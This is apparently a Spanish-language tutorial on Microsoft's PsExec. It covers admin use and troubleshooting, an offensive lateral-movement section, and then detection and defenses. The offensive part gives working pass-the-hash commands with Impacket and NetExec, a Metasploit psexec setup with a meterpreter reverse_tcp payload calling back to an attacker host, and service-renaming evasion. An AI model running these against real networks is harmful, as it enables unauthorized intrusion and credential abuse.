---
title: "PsExec: descarga, comandos, errores y uso en pentest"
description: "PsExec explicado: descarga oficial, comandos remotos, PowerShell, SYSTEM y Access denied. Después, pass the hash con Impacket, rastros en los logs y defensas."
image: /psexec-windows-download-comandi-lateral-movement.webp
draft: false
date: 2027-01-01
categories:
  - windows
subcategories:
  - active-directory
tags:
  - PsExec
  - Sysinternals
  - Windows
  - Active Directory
  - Lateral Movement
slug: psexec
keyword: psexec
ai_label: translated
---
**PsExec es la herramienta de Microsoft que ejecuta un comando en otro equipo Windows a través de la red.** Aquí tienes la descarga oficial, los comandos listos para usar y la solución a los errores más comunes. Después, el lado ofensivo: cómo se usa para el movimiento lateral, también desde Kali y solo con el hash, qué rastros deja y cómo detenerlo.

## ¿Qué es PsExec y para qué sirve?

PsExec forma parte de **PsTools**, la colección gratuita de herramientas de Sysinternals, que son de Microsoft. Le das el nombre de un equipo y un comando: él lo ejecuta allí y te devuelve el resultado. En ese equipo no tienes que instalar nada antes.

Un administrador lo usa para lanzar una revisión en muchas máquinas o arreglar un PC remoto. Quien ataca lo usa por el mismo motivo: con una contraseña válida pasa de un equipo al siguiente. MITRE lo cataloga como S0029 y lo relaciona con grupos como Volt Typhoon, Turla y Akira.

## Descargar e instalar PsExec

Descárgalo solo desde la [página oficial de Microsoft](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec). Un `psexec.exe` obtenido en otro sitio puede haber sido manipulado. Desde PowerShell:

```powershell
Invoke-WebRequest -Uri "https://download.sysinternals.com/files/PSTools.zip" -OutFile PSTools.zip
Expand-Archive PSTools.zip -DestinationPath C:\Tools\PSTools\

# Comprueba la firma de Microsoft
Get-AuthenticodeSignature C:\Tools\PSTools\PsExec64.exe | Format-List Status, SignerCertificate
```

No hay un programa de instalación: cópialo en una carpeta del `PATH` y ejecútalo. Dentro del archivo encontrarás `PsExec.exe` y `PsExec64.exe`, este último para sistemas de 64 bits. La primera vez acepta la licencia; si no, un script se queda parado esperando la ventana:

```cmd
copy C:\Tools\PSTools\PsExec.exe C:\Windows\System32\
psexec -accepteula
```

Funciona desde Windows 8.1 y Windows Server 2012 en adelante. Si el antivirus lo marca como «remote admin», no significa que esté infectado: Microsoft explica que las herramientas están limpias, pero algunos virus las han utilizado.

## Cómo funciona PsExec

PsExec usa piezas que Windows ya tiene: el uso compartido de archivos (**SMB**, puerto 445) y los servicios, es decir, los programas que se ejecutan en segundo plano.

![Qué hace PsExec cuando ejecutas un comando](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQxNiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtUdSBQQyB8IEVxdWlwbyByZW1vdG8mcXVvdDssICZxdW90OyEgMSAmZ3Q7IDIgfCBFbnRyYSBlbiBlbCByZWN1cnNvIGNvbXBhcnRpZG8gYWRtaW5pc3RyYXRpdm8mcXVvdDssICZxdW90OzEgJmd0OyAyIHwgQ29waWEgZWwgYXJjaGl2byBQU0VYRVNWQy5leGUmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgQ3JlYSBlIGluaWNpYSBlbCBzZXJ2aWNpbyBQU0VYRVNWQyZxdW90OywgJnF1b3Q7MiAmZ3Q7IDEgfCBEZXZ1ZWx2ZSBlbCByZXN1bHRhZG8gZGVsIGNvbWFuZG8mcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNDE2IiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iNDA0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iNDA0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iMTEwLjY0NiIgeT0iODkiIHdpZHRoPSIzMzguNzA4IiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiBFbnRyYSBlbiBlbCByZWN1cnNvIGNvbXBhcnRpZG88L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSIxMzQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZjAxMDMiPmFkbWluaXN0cmF0aXZvPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIxNjEiIHgyPSI0MTAiIHkyPSIxNjEiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjEwNC4wOTciIHk9IjE4NSIgd2lkdGg9IjM1MS44MDUiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIyMDciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIENvcGlhIGVsIGFyY2hpdm8gUFNFWEVTVkMuZXhlPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIyMzQiIHgyPSI0MTAiIHkyPSIyMzQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9Ijg3LjE0ODYiIHk9IjI1OCIgd2lkdGg9IjM4NS43MDMiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIyODAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIENyZWEgZSBpbmljaWEgZWwgc2VydmljaW8gUFNFWEVTVkM8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjMwNyIgeDI9IjQxMCIgeTI9IjMwNyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iOTYuOTcxMiIgeT0iMzMxIiB3aWR0aD0iMzY2LjA1OCIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjM1MyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gRGV2dWVsdmUgZWwgcmVzdWx0YWRvIGRlbCBjb21hbmRvPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIzODAiIHgyPSIxNTAiIHkyPSIzODAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTQ2IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5UdSBQQzwvdGV4dD4KICA8cmVjdCB4PSIyODgiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0MTQiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkVxdWlwbyByZW1vdG88L3RleHQ+Cjwvc3ZnPgo=)

El resultado vuelve por una **named pipe**, un canal con nombre que dos programas usan para comunicarse. Al final el servicio se elimina. No existe un interruptor para activar PsExec: en el equipo remoto tienen que darse tres cosas.

- **El puerto 445 abierto** hacia el equipo remoto.
- **Una cuenta de administrador** en ese equipo. No hace falta ser Domain Admin.
- **El recurso compartido `ADMIN$`** accesible y con permiso de escritura: es la carpeta `C:\Windows` vista desde la red, que Windows crea solo.

Para comprobarlas todas a la vez, intenta conectarte al recurso compartido. El asterisco hace que aparezca la petición de contraseña, que así no queda escrita:

```cmd
net use \\192.168.10.50\ADMIN$ /user:CORP\administrator *
```

Los detalles del protocolo están en la guía sobre SMB y el puerto 445.

## Cómo usar PsExec: sintaxis y ejemplos

Para usar PsExec, primero va el equipo, luego las opciones y al final el comando que quieres ejecutar:

```cmd
psexec \\computer [options] command [arguments]
```

| Opción | Qué hace |
| --- | --- |
| `-u` y `-p` | Usuario y contraseña. Sin `-p` la contraseña se pide y no se ve |
| `-s` | Ejecuta como SYSTEM, la cuenta más potente de la máquina |
| `-h` | Usa los derechos completos de administrador, si la cuenta los tiene |
| `-i` | Muestra el programa en el escritorio de la sesión indicada |
| `-c` | Copia antes tu programa en el equipo remoto |
| `-d` | No espera a que termine el programa |
| `-l` | Ejecuta con los derechos de un usuario limitado |
| `-w` | Carpeta de trabajo en el equipo remoto |
| `-n` | Segundos de espera para la conexión |
| `-r` | Cambia el nombre del servicio |
| `-accepteula`, `-nobanner` | Sin ventana de licencia, sin cabecera |

Evita `-p` cuando puedas. En la red la contraseña viaja cifrada, pero en tu PC queda en la línea de comandos, que los registros de Windows pueden guardar.

### Abrir un símbolo del sistema remoto

Es el uso más común: una ventana `cmd` que trabaja en el otro equipo.

```cmd
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd.exe
```

Escribe `hostname` para asegurarte de dónde estás, y `exit` para salir. Si te basta un comando, ponlo al final:

```cmd
:: Configuración de red
PsExec.exe \\192.168.10.50 -u CORP\administrator ipconfig /all

:: Quién está conectado
PsExec.exe \\192.168.10.50 -u CORP\administrator query user

:: Con una pipe hace falta cmd /c
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c "dir C:\Users | findstr /i admin"
```

Sin `-u` el comando se ejecuta con tu cuenta, pero desde allí no alcanza otros recursos de red. Si tiene que leer una carpeta compartida, indica el usuario con `-u`.

### PsExec como SYSTEM o como administrador

Con `-s` el comando se ejecuta como **SYSTEM**. Sirve para lo que ni un administrador puede tocar, por ejemplo las claves de registro SAM y SECURITY. También funciona en tu propio PC, si no indicas ningún equipo:

```cmd
:: Símbolo del sistema como SYSTEM en el equipo remoto
PsExec.exe \\192.168.10.50 -u CORP\administrator -s cmd.exe

:: Registro de sistema como SYSTEM en tu PC
psexec -i -d -s c:\windows\regedit.exe
```

```text
C:\Windows\system32> whoami
nt authority\system
```

Para los derechos completos de tu cuenta, sin convertirte en SYSTEM, usa `-h`. Para el segundo ejemplo, abre el símbolo del sistema con «Ejecutar como administrador».

### PsExec con PowerShell

PowerShell es un programa como cualquier otro: lo pones en lugar de `cmd.exe`. Para un script, cópialo antes al equipo remoto e indica la ruta completa, porque `-c` solo copia programas ejecutables:

```cmd
:: Un solo comando
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -Command "Get-Process | Select-Object -First 5"

:: Un script
copy C:\Tools\inventory.ps1 \\192.168.10.50\C$\Windows\Temp\inventory.ps1
PsExec.exe \\192.168.10.50 -u CORP\administrator powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Windows\Temp\inventory.ps1
```

### Lanzar programas, batch y MSI

```cmd
:: Copia un programa desde tu PC y lo ejecuta
PsExec.exe \\192.168.10.50 -u CORP\administrator -c C:\Tools\agent.exe

:: Un archivo por lotes que ya está allí
PsExec.exe \\192.168.10.50 -u CORP\administrator cmd /c C:\Scripts\cleanup.bat

:: Un paquete MSI, sin ventanas y sin reinicio
copy C:\Installers\7z2501-x64.msi \\192.168.10.50\C$\Windows\Temp\7z2501-x64.msi
PsExec.exe \\192.168.10.50 -u CORP\administrator msiexec /i C:\Windows\Temp\7z2501-x64.msi /qn /norestart
```

Las rutas que van después del comando son siempre las del equipo remoto.

### Varios equipos a la vez

Escribe un nombre por línea en un archivo de texto y pásalo con la arroba:

```cmd
PsExec.exe @targets.txt -u CORP\administrator hostname
```

Con `\\*` el comando se ejecuta en todos los equipos del dominio. Pruébalo antes en uno solo: un error ahí se convierte en un error en todas partes.

### Activar servicios y reiniciar un PC a distancia

Son las tareas para las que un administrador abre PsExec con más frecuencia, normalmente cuando los demás accesos todavía no están activados:

```cmd
:: Activa PowerShell Remoting
PsExec.exe \\192.168.10.50 -u CORP\administrator -s powershell.exe -NoProfile -Command "Enable-PSRemoting -Force"

:: Activa el Escritorio remoto
PsExec.exe \\192.168.10.50 -u CORP\administrator -s reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f

:: Actualiza las directivas de grupo
PsExec.exe \\192.168.10.50 -u CORP\administrator gpupdate /force

:: Reinicia dentro de un minuto: aquí PsExec no hace falta
shutdown /r /m \\192.168.10.50 /t 60
```

Para el Escritorio remoto también debe estar abierta su regla en el firewall. Quien ataca usa los mismos comandos para abrirse una segunda vía: si los encuentras en los logs, pregunta quién los lanzó.

## PsExec: acceso denegado (Access is denied) y otros errores

**Access is denied** (acceso denegado) tiene tres causas frecuentes:

1. **La cuenta no es administradora** en ese equipo. Lo compruebas con `net use`, como antes.
2. **Es una cuenta local y Windows le quita los derechos desde la red.** Es una protección de UAC: afecta a las cuentas locales, no a las de dominio. La solución limpia es una cuenta de dominio que sea administradora de ese PC.
3. **El antivirus bloquea** la copia del archivo o la creación del servicio. Revisa sus avisos en el equipo remoto.

Para saber si la protección de UAC está activa, en el equipo remoto:

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
```

Si el valor no existe o es 0, la protección está activa. Con 1 está desactivada: sirve en un laboratorio, no en una empresa, porque vuelve a abrir el camino a las cuentas locales robadas.

| Mensaje | Qué revisar |
| --- | --- |
| «PsExec no se reconoce como un comando interno o externo» | El símbolo del sistema no encuentra el archivo: entra en la carpeta donde lo extrajiste, o cópialo en `C:\Windows\System32` |
| `The network path was not found` | Equipo apagado, nombre incorrecto o puerto 445 cerrado. Prueba con la dirección IP |
| `Couldn't install PSEXESVC service` | Permisos, antivirus o recurso compartido `ADMIN$` desactivado |
| `The specified service already exists` | Ha quedado el servicio anterior: elimínalo con `sc delete PSEXESVC` |
| `The handle is invalid` | Vuelve a intentarlo con `-h` o con `-i` |

## PsExec en el pentest: movimiento lateral

El movimiento lateral consiste en pasar de un equipo comprometido a los demás. Con una contraseña o un hash de administrador, PsExec te da una shell SYSTEM en pocos segundos. Los comandos que siguen son para laboratorios, CTF y pruebas autorizadas por escrito.

Las credenciales suelen llegar de un volcado de credenciales, de Kerberoasting o de una contraseña reutilizada. Antes de lanzarlo en todas partes, pregúntale a BloodHound qué máquina te acerca al objetivo: cada intento deja rastro.

### impacket-psexec desde Kali

Desde Linux se usa `psexec.py` de Impacket, que en Kali se llama `impacket-psexec`. Hace lo mismo con un servicio distinto, y en lugar de la contraseña acepta también el hash o un ticket:

```bash
# Se pide la contraseña
impacket-psexec CORP/administrator@192.168.10.50

# Con el hash NT (pass the hash)
impacket-psexec -hashes :<NTHASH> CORP/administrator@192.168.10.50

# Con un ticket de Kerberos que ya tienes
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass CORP.LOCAL/administrator@fileserver01.corp.local

# Un solo comando, sin abrir la shell
impacket-psexec CORP/administrator@192.168.10.50 "ipconfig /all"
```

```text
[*] Requesting shares on 192.168.10.50.....
[*] Found writable share ADMIN$
[*] Uploading file hKpLm9xQ.exe
[*] Opening SVCManager on 192.168.10.50.....
[*] Creating service aBcD on 192.168.10.50.....
[*] Starting service aBcD.....
[!] Press help for extra shell commands

C:\Windows\system32> whoami
nt authority\system
```

El pass the hash funciona porque Windows, con la autenticación NTLM, usa el hash y no la contraseña. Con Kerberos necesita el nombre del equipo, nunca la IP. Desde la shell, `lget` descarga un archivo y `lput` sube uno. Si las letras acentuadas salen mal, añade `-codec ibm850`.

### Encontrar dónde funcionan las credenciales

NetExec prueba una cuenta en toda la red. Donde aparezca `Pwn3d!` eres administrador, así que PsExec funcionará:

```bash
nxc smb 192.168.10.0/24 -u administrator -H <NTHASH>

# Ejecuta un comando
nxc smb 192.168.10.50 -u administrator -H <NTHASH> -x "whoami" --exec-method smbexec
```

Infórmate antes sobre la directiva de bloqueo de cuentas. Un hash incorrecto probado varias veces puede bloquear a un usuario real.

### PsExec con Metasploit

El módulo de Metasploit hace el mismo trabajo y te deja una sesión Meterpreter. En `SMBPass` puedes poner la contraseña o el par de hashes:

```text
msf > use exploit/windows/smb/psexec
set RHOSTS 192.168.10.50
set SMBDomain CORP
set SMBUser administrator
set SMBPass <LMHASH>:<NTHASH>
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.10.5
run
```

Sube un programa al objetivo, y eso hace que un antivirus lo bloquee con más facilidad.

### Hacer lo mismo sin PsExec

PsExec automatiza algo que Windows ya sabe hacer con `sc.exe`. Si no puedes llevar herramientas, crea tú el servicio:

```cmd
:: Crea el servicio, lo inicia y lee el resultado
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\Windows\Temp\o.txt" start= demand
sc.exe \\TARGET start HTSvc
type \\TARGET\C$\Windows\Temp\o.txt

:: Limpia
sc.exe \\TARGET delete HTSvc
del \\TARGET\C$\Windows\Temp\o.txt
```

El arranque termina con un error de tiempo agotado, porque `cmd.exe` no es un servicio real. Pero el comando ya se ha ejecutado. Si en cambio la máquina tiene salida a Internet, PsExec se puede lanzar sin descargarlo:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

### Cambiar el nombre del servicio: qué sigue visible

En una prueba acordada puedes comprobar si los defensores buscan solo el nombre `PSEXESVC`:

```cmd
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

```bash
impacket-psexec CORP/administrator@192.168.10.50 -service-name HTSvc -remote-binary-name svcvol.exe
```

El nombre cambia, lo demás no. Windows registra igualmente un servicio nuevo. En el código de Impacket 0.13.1 siguen iguales también los nombres de las pipes: la principal se llama `RemCom_communicaton`, con una errata que ningún programa normal tiene.

## Alternativas a PsExec

| Herramienta | Puerto | Copia un archivo | Crea un servicio | Cuándo elegirla |
| --- | --- | --- | --- | --- |
| PsExec | 445 | Sí | Sí | Estás en Windows y necesitas SYSTEM ya |
| impacket-psexec | 445 | Sí | Sí | Estás en Linux, o solo tienes el hash |
| smbexec | 445 | No | Sí, en cada comando | Bloquean el programa que subes |
| wmiexec | 135 y 445 | No | No | Quieres evitar el servicio |
| dcomexec | 135 y 445 | No | No | WMI está bloqueado |
| Evil-WinRM | 5985 | No | No | WinRM está activo y quieres PowerShell |

Para administrar cada día tus equipos, la mejor opción es PowerShell Remoting: sin archivos copiados ni servicios creados. PsExec sigue siendo práctico cuando WinRM está desactivado o necesitas SYSTEM.

## PSEXESVC.exe: reconocer PsExec en los logs

`PSEXESVC.exe` es la parte de PsExec que se ejecuta en el equipo remoto, en `C:\Windows`. Si la encuentras y ningún administrador usa PsExec, trátala como una intrusión hasta que tengas una explicación.

| Evento | Registro | Qué te dice |
| --- | --- | --- |
| 7045 | System | Se ha instalado un servicio: nombre, archivo y cuenta |
| 4697 | Security | Lo mismo, si está activada la auditoría «Security System Extension» |
| 4624 tipo 3 | Security | Acceso desde la red: quién y desde dónde |
| 4672 | Security | El acceso tuvo derechos de administrador |
| 5145 | Security | Archivo abierto o escrito en `ADMIN$` |
| Sysmon 11 | Sysmon | Archivo creado en `C:\Windows` |
| Sysmon 17 y 18 | Sysmon | Pipe creada o usada |

Empieza por el 7045, que no requiere configuración. Busca todos los servicios nuevos, no solo los que tienen el nombre famoso:

```powershell
Get-WinEvent -FilterHashtable @{LogName='System'; Id=7045} |
    Select-Object TimeCreated, Message
```

Luego cruza las señales: un acceso de tipo 3, un archivo nuevo en `C:\Windows` y un servicio nuevo en el mismo minuto son PsExec o algo parecido, con cualquier nombre. Lo que significa el tipo 3 se explica en la guía sobre los tipos de inicio de sesión.

### Los rastros que a menudo se escapan

Hemos abierto el programa oficial para ver qué escribe, sin ejecutarlo. Además del servicio, usa un archivo de clave:

- **`PSEXEC-<HOST>-<8 digits>.key`** en `C:\Windows`. El nombre sigue siempre este patrón, así que es buena pista incluso si el servicio tiene otro nombre.
- **`\pipe\PSEXESVC`**, la pipe de PsExec. Para Impacket busca `RemCom_`.
- **`EulaAccepted`** en el registro del equipo desde el que partió el ataque: indica que allí alguien usó PsExec.

```powershell
# En el equipo comprometido
Get-ChildItem C:\Windows\PSEXEC-*.key

# En el equipo de origen, con el usuario sospechoso
reg query HKCU\Software\Sysinternals\PsExec /v EulaAccepted
```

### Eliminar un servicio que quedó

Si la conexión se corta, el servicio puede quedarse. Si sospechas de un ataque, guarda antes archivos y logs, y luego:

```cmd
sc query PSEXESVC
sc stop PSEXESVC
sc delete PSEXESVC
del C:\Windows\PSEXESVC.exe
```

## Cómo defenderse de PsExec

PsExec no aprovecha un fallo: usa credenciales válidas. Quitar el programa sirve de poco; lo que importa es que las contraseñas robadas no sirvan. Por orden de importancia:

1. **Contraseñas distintas para cada administrador local**, con [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview), que las cambia automáticamente. Así un hash robado vale para un solo PC.
2. **Puerto 445 cerrado entre los PC de los usuarios.** Dos puestos de trabajo casi nunca necesitan comunicarse entre sí, y basta el firewall de Windows.
3. **`LocalAccountTokenFilterPolicy` en 0** o ausente, como viene por defecto en Windows.
4. **La regla de Defender** que bloquea los procesos creados por PsExec y WMI. Actívala primero en modo de solo registro.
5. **Administradores del dominio solo en los servidores que los necesitan**, nunca en los PC de los usuarios.

La regla de Defender se activa así, desde PowerShell como administrador:

```powershell
# Primero solo registro, para ver qué bloquearía
Add-MpPreference -AttackSurfaceReductionRules_Ids d1e49aac-8f56-4280-b9ba-993a6d77406c -AttackSurfaceReductionRules_Actions AuditMode
```

Cuando ya no veas usos legítimos, pasa de `AuditMode` a `Enabled`. No la uses si gestionas los PC con Microsoft Configuration Manager: su cliente depende de WMI.

## Preguntas frecuentes sobre PsExec

### ¿PsExec es un virus o es seguro?

Es una herramienta de Microsoft firmada, así que es segura si la descargas del sitio oficial. Los antivirus la marcan porque muchos atacantes la usan.

### ¿Cómo uso PsExec con otro usuario?

Con `-u DOMAIN\user`. Te pedirá la contraseña. Para los derechos completos de administrador añade `-h`.

### ¿PsExec funciona con el hash en lugar de la contraseña?

El de Sysinternals no tiene una opción para el hash. `impacket-psexec` sí, con `-hashes`.

### ¿PsExec viene incluido en Windows 11?

No, hay que descargarlo aparte. Después se usa como en las versiones anteriores.

### ¿PsExec deja rastros?

Sí: al menos el evento 7045 y el acceso desde la red. Cambiar el nombre del servicio no los elimina.

## Fuentes

- [PsExec - Sysinternals - Microsoft Learn](https://learn.microsoft.com/en-us/sysinternals/downloads/psexec)
- [PsExec, Software S0029 - MITRE ATT&CK](https://attack.mitre.org/software/S0029/)
- [Referencia de las reglas de reducción de la superficie de ataque - Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/attack-surface-reduction-rules-reference)
